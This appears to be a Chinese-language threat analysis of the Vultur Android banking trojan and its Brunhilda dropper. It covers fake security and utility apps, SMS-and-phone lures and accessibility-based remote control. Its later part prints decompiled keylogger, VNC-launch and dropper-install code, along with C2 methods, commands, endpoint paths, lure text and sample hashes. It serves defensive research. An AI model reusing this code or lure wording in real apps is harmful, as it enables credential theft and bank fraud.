# [事件] Vultur 伪装McAfee Security与短信电话混合社工VNC控屏木马

* **攻击类型**：高危权限诱导 · 短信与电话混合社工（TOAD）+ 两阶段 Dropper（Brunhilda）+ Android 无障碍服务与 VNC/MediaProjection 远控木马（Device Takeover / On-Device Fraud）
* **活跃时间与地区**：2021 年 3 月（ThreatFabric 首次发现）至 2024 年 4 月（NCC Group / Fox-IT 披露短信电话混合社工新变体） · 重点针对意大利、澳大利亚、西班牙及欧美多国银行与加密货币钱包用户 · ThreatFabric 追踪到 Brunhilda 投递团伙关联投放量超 30,000 次（其中单个 Google Play 伪装投递器安装量超 5,000+，部分投递器超 10,000+）；Targeted App 涵盖数十家意大利、澳大利亚、西班牙银行及 20 余款主流加密钱包与社交软件
* **涉事软件与样本**：
  * **伪装应用 / 投递器与载荷名**：篡改版 `McAfee Security`（`com.wsandroid.suite`，使用 AOSP 测试密钥 `Email=android@android.com, CN=Android, O=Android, L=Mountain View, C=US` 重签名）、`Protection Guard`（Brunhilda 投递器 `com.protectionguard.app`；Vultur 载荷 `com.appsmastersafey`）、`Authenticator 2FA`（`com.datasafeaccountsanddata.club`）、`Piccolo Filemanager`（一阶段投递器 `com.piccolo.filemanager`；二阶段载荷 `com.trouba.terrasse`）、`RecoverFiles`（一阶段投递器 `com.umac.recoverallfilepro`）
  * **恶意家族与投递框架**：`Vultur` Android 银行远控木马 / `Brunhilda` 投递框架（另关联滥用合法工具 `AlphaVNC` 与 `ngrok` 内网穿透隧道）
  * **高危权限与服务组件**：`BIND_ACCESSIBILITY_SERVICE`（`AcService`、`Antivirus Protection`）、`REQUEST_INSTALL_PACKAGES`、`SYSTEM_ALERT_WINDOW` / `TYPE_ACCESSIBILITY_OVERLAY`、`MediaProjection` / `createVirtualDisplay`、`QUERY_ALL_PACKAGES`、`MANAGE_EXTERNAL_STORAGE`、`WRITE_SETTINGS`、`DeviceAdmin`、`VpnService`
  * **SHA-256 哈希与本地归档**：
    * `d3dc4e22611ed20d700b6dd292ffddbc595c42453f18879f2ae4693a4d4d925a`（Brunhilda Dropper：`Protection Guard` / `com.protectionguard.app`）
    * `f4d7e9ec4eda034c29b8d73d479084658858f56e67909c2ffedf9223d7ca9bd2`（Vultur：`Protection Guard` / `com.appsmastersafey`）
    * `7ca6989ccfb0ad0571aef7b263125410a5037976f41e17ee7c022097f827bd74`（Vultur：`Authenticator 2FA` / `com.datasafeaccountsanddata.club`）
    * `14f8c7b4b5cca8e02598309a1192d51f241ea68192c3cab5fb4ab9399d75f505`（Vultur 篡改版 `McAfee Security` / `com.wsandroid.suite`，本地样本：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_14f8c7b4b5cca8e0.apk`）
    * `bca6f9f22b2045e8218f07dd76ce2759fa21e542c2e76e3733fed99153207d39`（Vultur 一阶段 Dropper `Piccolo Filemanager` / `com.piccolo.filemanager`，本地样本：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_bca6f9f22b2045e8.apk`）
    * `e907e2a4dc7455d068b1f5a28fbda8ea8abdb30e0c19a6200083ad2fb607961d`（Vultur 二阶段载荷 `Piccolo Filemanager` / `com.trouba.terrasse`，本地样本：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_e907e2a4dc7455d0.apk`）
    * `4c950bb7556d287bb740e7dcadabbb46d467df25a3309e664a8255c18b1715b0`（Vultur 一阶段 Dropper `RecoverFiles` / `com.umac.recoverallfilepro`，本地样本：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_4c950bb7556d287b.apk`）

---

### 攻击链路完整还原

#### 阶段 1：接触与引流（Google Play 商店工具伪装 / 短信与电话混合社工 TOAD）

* **行为序列与强迫交互**：
  1. **路径 A · 官方商店实用工具伪装投递（2021–2023 年早期及常规路线）**：攻击团伙通过自研投递框架 `Brunhilda` 将一阶段 Dropper 上架 Google Play 与第三方非官方应用商店，伪装成健身应用、双因素认证器（`Authenticator 2FA`）、安全工具（`Protection Guard`）、开源文件管理器换皮应用（`Piccolo Filemanager`，基于 GPL 开源 `Amaze File Manager`）或数据恢复工具（`RecoverFiles`）。一阶段应用完整保留合法工具界面与基础功能以通过商店自动化审查，且 Manifest 中刻意不声明无障碍服务与设备管理器权限。
  2. **路径 B · 短信 + 电话混合社工诱导（2024 年 NCC Group / Fox-IT 披露最新战役）**：攻击者不再仅依赖商店上架，而是向目标发送第一条诱骗短信（声称账户异常或诱导联系客服），诱使受害者主动拨打短信中的电话号码；受害者回拨后，电话另一端的诈骗话务员立即发出第二条短信，内含一阶段 Brunhilda 投递器下载链接，伪装成篡改版 `McAfee Security` 安全应用。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（2024 年短信+电话混合社工战役，NCC Group）】**
> * 第一条短信诱导受害者拨打指定电话；当受害者致电该号码后，诈骗分子向受害者发送第二条短信，内附指向篡改版 `McAfee Security` 投递器应用（modified version of the McAfee Security app）的下载链接。
>
> **【本地实样界面文案（`McAfee Security` 篡改外壳 `14f8c7b4` 数据泄露恐吓卡片）】**
> * `account_breached_card_title`：`"Your info's been stolen but we can help"`（“您的信息已被窃取，但我们可以提供帮助”；另有日文资源 `"お客様の情報が盗まれましたが、マカフィーにお任せください"`）
> * `account_breached_card_desc`：`"Don't worry, we'll guide you through how to make yourself safer."`（“别担心，我们将引导您逐步提升设备安全性。”）
> * `add_bank_account_desc` / `add_credit_card_desc`：`"This lets us check if your bank account's been exposed in any data breaches."`（“这使我们能够检查您的银行账户是否在任何数据泄露事件中曝光。”）
>
> **【本地实样界面文案（`RecoverFiles` 恢复工具诱饵 `4c950bb7`）】**
> * 主界面显示 `"Recovery Files"`，提供 `"START"`、`"TRANSLATE"` 与 `"IMAGES"` / `"AUDIOS"` / `"VIDEOS"` 分类按钮，随后触发系统文件媒体权限弹窗 `"Allow RecoverFiles to access photos and media on your device?"`（“允许 RecoverFiles 访问您设备上的照片和媒体内容吗？”）。

![阶段 1 实景（本机实拍）：Vultur 一阶段释放器 RecoverFiles（4c950bb7）伪装数据恢复首页，呈现 START 与 TRANSLATE 引导按钮](../../../../assets/samples/android/4c950bb7556d_emu_step1.png)

![阶段 1 实景（本机实拍）：Vultur 一阶段释放器 RecoverFiles（4c950bb7）进入文件恢复分类页后弹出系统存储权限授权弹窗](../../../../assets/samples/android/4c950bb7556d_emu_step2.png)

---

#### 阶段 2：诱导进入与二阶段载荷释放（注册筛查与侧载更新）

* **行为序列与强迫交互**：
  1. 一阶段投递器启动后，通过 gRPC（早期版本使用 JSON-RPC）向 Brunhilda C2 服务器发送设备注册请求，上报包名、Android 版本、设备型号与系统语言，并获取 `appToken` 作为设备标识。
  2. 注册成功后，投递器从 C2 拉取扩展配置并写入 `SharedPreferences` 的 `mcfg` 与 `info:pld` 字段，后者包含待下载应用的包名、文件大小、分块信息与 XOR 解密密钥。
  3. 投递器在后台通过 `Install()` 流程下载并 XOR 解密后续载荷，随即利用 `REQUEST_INSTALL_PACKAGES` 权限以“应用更新”或“安装必需扩展/安全防护组件”的名义诱导受害者允许未知来源安装，从而将同包名/同图标或隐藏无障碍功能的 Vultur 核心载荷作为更新包覆写安装到设备中。
  4. 在 2024 年新版战役中，投递器进一步演进为依次部署 **三个加密载荷**：在设备成功注册 Brunhilda C2 后，通过动态即时解密展开，最后两个 Vultur 载荷相互调用对方功能以对抗静态分析与单包查杀。
* **真实诱骗原话 / 界面文案**：
  * 原文及本地实样中未披露本阶段更新安装弹窗的独立整段对话原话；C2 配置更新流程依赖系统未知来源安装及应用更新提示完成诱导。

---

#### 阶段 3：端内隐藏图标、诱导开启无障碍权限与防卸载自保

* **行为序列与强迫交互**：
  1. Vultur 核心载荷启动后首先隐藏桌面启动器图标，使受害者无法在常规应用抽屉中发现该应用。
  2. 随后调用从 `Alien` 银行木马借用的 WebView 覆盖引导页（或本地多语种 HTML 引导页），将服务伪装为安全防护组件（如 `Antivirus Protection` / `Protection Guard`），诱导受害者在系统设置中开启 `AccessibilityService`（无障碍服务）以及设备管理员、悬浮窗/VPN 等关键权限。
  3. 一旦取得无障碍服务权限，木马即刻建立防卸载回环：每当监测到用户进入系统“应用详情（App info）”页面试图卸载木马时，自动通过无障碍点击“返回（Back）”按钮将用户强行退回系统设置主页，使其无法触及卸载按钮；同时对受阻挡的杀软或安全页面弹出假提示进行拦截干扰。
* **真实诱骗原话 / 界面文案**：

> **【本地实样配置与界面文案（Vultur 二阶段载荷 `com.trouba.terrasse` / `e907e2a4`）】**
> * 无障碍服务名称 `accessibility_service_label`：`"Antivirus Protection"`（“防病毒保护”）
> * 无障碍服务描述 `accessibility_service_description`（单字段混拼英/意/荷/法四语种）：`"=== ENG\nWe are very sensitive for your safety, this service check your phone parameters from third party changes\n=== IT\nSiamo molto sensibili..."`（“我们非常重视您的安全，此服务用于检查您的手机参数是否遭到第三方篡改……”）
> * 意大利语 HTML 引导页原文 `html_text_start`：`"Grazie per averci scelto. Per motivi di sicurezza è necessario attivare il servizio Protezione antivirus. Toccare Servizi installati, quindi attivare il menu Protezione antivirus"`（“感谢选择我们。出于安全原因，需要启用‘防病毒保护’服务。请点击‘已安装的服务’，然后开启‘防病毒保护’菜单。”）
> * 假冒 Play 商店不兼容退场烟雾弹弹窗（`close_dialog_message_9/10`）：`"This update is incompatible with the current version of the Play Store and will be removed"`（“此更新与当前版本的 Play 商店不兼容，将被移除”）
> * 拦截安全排查页弹窗（`toast_blocked_package`）：`"Temporarily Unavailable"`（“暂时不可用”）

![阶段 3 实景（本机实拍）：Vultur 二阶段载荷 com.trouba.terrasse（e907e2a4）在真机 UTG 测试中隐藏桌面应用图标且不出现在应用抽屉列表](../../../../assets/samples/android/e907e2a4dc74_utg_storyboard.png)

---

#### 阶段 4：全屏录屏监控、按键记录与本机远控盗刷（On-Device Fraud）

* **行为序列与强迫交互**：
  1. **前景应用监测与自动录屏（2021 初代机制）**：木马通过无障碍事件实时识别前台应用；一旦检测到受害者打开目标列表中的银行 App 或加密货币钱包，立即启动基于 `AlphaVNC`（原生库 `libavnc.so`）的屏幕共享与录制服务，并通过下载对应架构的 `ngrok`（`arm` 或 `386`）建立内网穿透隧道暴露 VNC 服务端口，实现受害者登录凭据、密码与动态令牌的全程捕获。此时通知栏可能显示伪装名（如 `"Protection Guard"`）正在投射屏幕。
  2. **精准键盘记录**：针对 WhatsApp、Viber、TikTok、Facebook / Messenger 等社交目标应用，木马触发 `keylog(AccessibilityEvent)` 监听 `TYPE_VIEW_CLICKED`（`1`）与 `TYPE_VIEW_TEXT_CHANGED`（`16`）事件，按包名与时间戳格式化记录所有输入字符。
  3. **加密 C2 与 41 条无障碍远控指令直连控屏（2024 升级机制）**：新版 Vultur 加密全部 C2 通信，新增 7 个 C2 方法与 41 条 Firebase Cloud Messaging（FCM）指令，直接通过 Android 无障碍服务下发远程点击、滑动、解锁与输入操作，取代早期依赖第三方 `AlphaVNC` 与 `ngrok` 的方式，在受害者自己的常用设备上直接完成本机转账与加密货币窃取（On-Device Fraud），彻底绕过银行基于新设备或异地 IP 的风控拦截。
* **真实诱骗原话 / 界面文案**：
  * 原文未披露本阶段新增面向受害者的文字话术；木马在后台静默录屏或由攻击者通过无障碍远控操作完成盗刷，遇到部分应用时利用伪装的 `"Protection Guard"` 投屏通知掩护。

---

### 真实样本静态逆向与代码对抗特征

1. **无障碍键盘记录核心逻辑（ThreatFabric 逆向 `AcService`）**：
   * 仅当 `keyLoggerManager.KeyloggerActive` 为真且目标包名命中监测列表时，捕获事件类型为 `1` 或 `16` 的文本内容并按包名聚合上报：

```java
public static void keylog(AccessibilityEvent event) {
    String data;
    if (!keyLoggerManager.KeyloggerActive) {
        return;
    }
    String v1 = event.getPackageName() == null ? "Unknown" : event.getPackageName().toString();
    if (AcService.keyloggerManager.isPkgKeylogged(v1)) {
        return;
    }
    try {
        new SimpleDateFormat("MM/dd/yyyy, HH:mm:ss z", Locale.US).format(Calendar.getInstance().getTime());
        if (!v1.equals(keyLoggerManager.packageName)) {
            if (keyLoggerManager.dataToBeSent.length() != 0) {
                keyLoggerManager.formattedData = keyLoggerManager.formattedData + keyLoggerManager.packageName + " | " + keyLoggerManager.dataToBeSent + "\n";
            }
            keyLoggerManager.packageName = v1;
            keyLoggerManager.dataToBeSent = "";
        }
        int v12 = event.getEventType();
        if (v12 == 1) {
            data = event.getText().toString();
        } else {
            if (v12 != 16) {
                return;
            }
            data = event.getText().toString();
        }
        if (keyLoggerManager.replaceNumbersFlag) {
            data = data.replaceAll("[^0-9]", "");
        }
        if (data.length() != 0) {
            keyLoggerManager.dataToBeSent = keyLoggerManager.dataToBeSent + data;
            return;
        }
    } catch (Exception v0) {
        return;
    }
}
```

2. **Native 层 AlphaVNC 服务启动封装（`LvWrapper` + `libavnc.so`）**：

```java
public static void startVnc(FileDescriptor fileDescriptor, VncSessionConfig config, o arg12, int arg13, int arg14, int arg15) {
    C2Commands.log("VNC: START VNC SERVICE");
    LvWrapper._instance.config = config;
    LvWrapper._instance.hThread = new HandlerThread("nUt");
    LvWrapper._instance.hThread.start();
    LvWrapper._instance.rThread = new HandlerThread("rCt");
    LvWrapper._instance.rThread.start();
    LvWrapper._instance.startThread = new Thread(new Runnable() {
        @Override
        public void run() {
            String v5 = config.getPw();
            int v6 = config.getVncPort();
            C2Commands.log("VNC: EXIT CODE = " + LvWrapper._instance.nstart_vnc(fileDescriptor, arg13, arg14, arg15, v5, v6));
            ((a.a.a.ScreenCapture.a) arg12).a();
        }
    });
    LvWrapper._instance.startThread.start();
}
```

3. **Brunhilda 投递器循环等待状态机与覆盖安装逻辑**：

```java
public final void Install() {
    ((PowerManager) this.getSystemService("power")).newWakeLock(1, "wl:2").acquire();
    this.f(100);
    b v0 = new b(this);
    v0.a();
    while (SPUtils.getState() < 8) {
        if (SPUtils.getState() < 6) {
            try {
                Thread.sleep(500L);
            } catch (InterruptedException v1) {
                v1.printStackTrace();
            }
            continue;
        }
        f0.installPackage();
        try {
            Thread.sleep(500L);
        } catch (InterruptedException v1_1) {
            v1_1.printStackTrace();
        }
        new Thread(h.b).start();
    }
    this.stopAll();
    v0.unregisterReceiver();
}
```

4. **早期版 C2 方法、FCM 指令集与 HTTP 端点**：
   * **Bot 上行 JSON-RPC 方法**：`vnc.register`（设备注册）、`vnc.status`（DeviceAdmin/无障碍/亮屏状态与 VNC 地址）、`vnc.apps`（已安装包列表）、`vnc.keylog`（按键日志）、`vnc.syslog`（运行日志）、`crash.logs`（借助无障碍记录全屏文本）。
   * **早期 FCM 下发指令**：`registered`、`start`（拉起 `ngrok` 与 VNC）、`stop`（清除地址并杀掉 `ngrok` 与 VNC 服务）、`unlock`（解锁屏幕）、`delete`（卸载自身）、`pattern`（执行手势/滑动轨迹）；2024 年新版在此基础上新增 7 个 C2 方法与 41 条 FCM 指令。
   * **C2 服务端路径**：`/rpc/`（JSON-RPC 通信）、`/upload/`（POST 上传录屏等文件）、`/version/app/?filename=ngrok&arch={arm|386}`（按 CPU 架构下载 `ngrok`）。
5. **本地实样对照特征**：
   * `14f8c7b4`（60,125,339 字节，`com.wsandroid.suite`）：全套复刻正版 McAfee Security 多语种资源与 Lottie 动效（`res/raw/network_attack.json`、`res/raw/vpn_turn_off.json`）及本地 VPN 组件（`SafeBrowsingService`、`PolarVpnService`），使用公开 AOSP `testkey`（`android@android.com`）重签名并植入 `DexClassLoader`、`PackageInstaller$Session`、`TYPE_ACCESSIBILITY_OVERLAY`、`FLAG_SECURE` 等敏感 API。
   * `bca6f9f2`（6,131,098 字节，`com.piccolo.filemanager`，2 个 DEX）与 `4c950bb7`（3,454,589 字节，`com.umac.recoverallfilepro`，1 个 DEX）：均为无无障碍服务的“零无障碍一阶段投放器”，声明 `REQUEST_INSTALL_PACKAGES`、`QUERY_ALL_PACKAGES`、`DUMP` 等权限用于过渡释放二阶段木马。
   * `e907e2a4`（2,245,401 字节，`com.trouba.terrasse`，1 个未加壳 DEX 共 2,237,728 字节）：配套二阶段核心载荷，Manifest 声明 26 项权限并显式包含 `AcService`、`BIND_ACCESSIBILITY_SERVICE`、`MediaProjection`、`createVirtualDisplay`、`QUERY_ALL_PACKAGES`、`WRITE_SETTINGS`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [NCC Group Fox-IT Releases New Tech Blog Analyzing Vultur Android Malware](https://www.nccgroup.com/newsroom/ncc-groups-fox-it-releases-new-tech-blog-analyzing-the-vultur-android-malware)
  * [Vultur, with a V for VNC - ThreatFabric](https://www.threatfabric.com/blogs/vultur-v-for-vnc)
* **真实下载样本**：
  * SHA-256 `14f8c7b4b5cca8e02598309a1192d51f241ea68192c3cab5fb4ab9399d75f505`（`com.wsandroid.suite` / `McAfee Security`）：本地总库 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Vultur_14f8c7b4b5cc_14f8c7b4b5cca8e02598309a1192d51f241ea68192c3cab5fb4ab9399d75f505.zip` 及解包样本 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_14f8c7b4b5cca8e0.apk`（[MalwareBazaar 检索](https://bazaar.abuse.ch/sample/14f8c7b4b5cca8e02598309a1192d51f241ea68192c3cab5fb4ab9399d75f505/)）
  * SHA-256 `bca6f9f22b2045e8218f07dd76ce2759fa21e542c2e76e3733fed99153207d39`（`com.piccolo.filemanager` / `Piccolo Filemanager` Stage-1）：本地总库 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Vultur_bca6f9f22b20_bca6f9f22b2045e8218f07dd76ce2759fa21e542c2e76e3733fed99153207d39.zip` 及解包样本 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_bca6f9f22b2045e8.apk`（[MalwareBazaar 检索](https://bazaar.abuse.ch/sample/bca6f9f22b2045e8218f07dd76ce2759fa21e542c2e76e3733fed99153207d39/)）
  * SHA-256 `e907e2a4dc7455d068b1f5a28fbda8ea8abdb30e0c19a6200083ad2fb607961d`（`com.trouba.terrasse` / `Piccolo Filemanager` Stage-2）：本地总库 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Vultur_e907e2a4dc74_e907e2a4dc7455d068b1f5a28fbda8ea8abdb30e0c19a6200083ad2fb607961d.zip` 及解包样本 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_e907e2a4dc7455d0.apk`（[MalwareBazaar 检索](https://bazaar.abuse.ch/sample/e907e2a4dc7455d068b1f5a28fbda8ea8abdb30e0c19a6200083ad2fb607961d/)）
  * SHA-256 `4c950bb7556d287bb740e7dcadabbb46d467df25a3309e664a8255c18b1715b0`（`com.umac.recoverallfilepro` / `RecoverFiles` Stage-1）：本地总库 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Vultur_4c950bb7556d_4c950bb7556d287bb740e7dcadabbb46d467df25a3309e664a8255c18b1715b0.zip` 及解包样本 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/Vultur_4c950bb7556d287b.apk`（[MalwareBazaar 检索](https://bazaar.abuse.ch/sample/4c950bb7556d287bb740e7dcadabbb46d467df25a3309e664a8255c18b1715b0/)）
* 同案合并归档补充哈希（源自合并前同实例条目 `[事件] Vultur假McAfee_Security短信回拨混合社工与AlphaVNC远控木马.md`）：`001fd4af41df8883957c515703e9b6b08e36fde3fd1d127b283ee75a32d575fc`、`7337a79d832a57531b20b09c2fc17b4257a6d4e93fcaeb961eb7c6a95b071a06`、`7f1a344d8141e75c69a3c5cf61197f1d4b5038053fd777a68589ecdb29168e0c`、`edef007f1ca60fdf75a7d5c5ffe09f1fc3fb560153633ec18c5ddb46cc75ea21`、`fc8c69bddd40a24d6d28fbf0c0d43a1a57067b19e6c3cc07e2664ef4879c221b`
* [NCC Group (Fox-IT): Android Malware Vultur Expands Its Wingspan (2024-03)](https://www.nccgroup.com/research/android-malware-vultur-expands-its-wingspan)
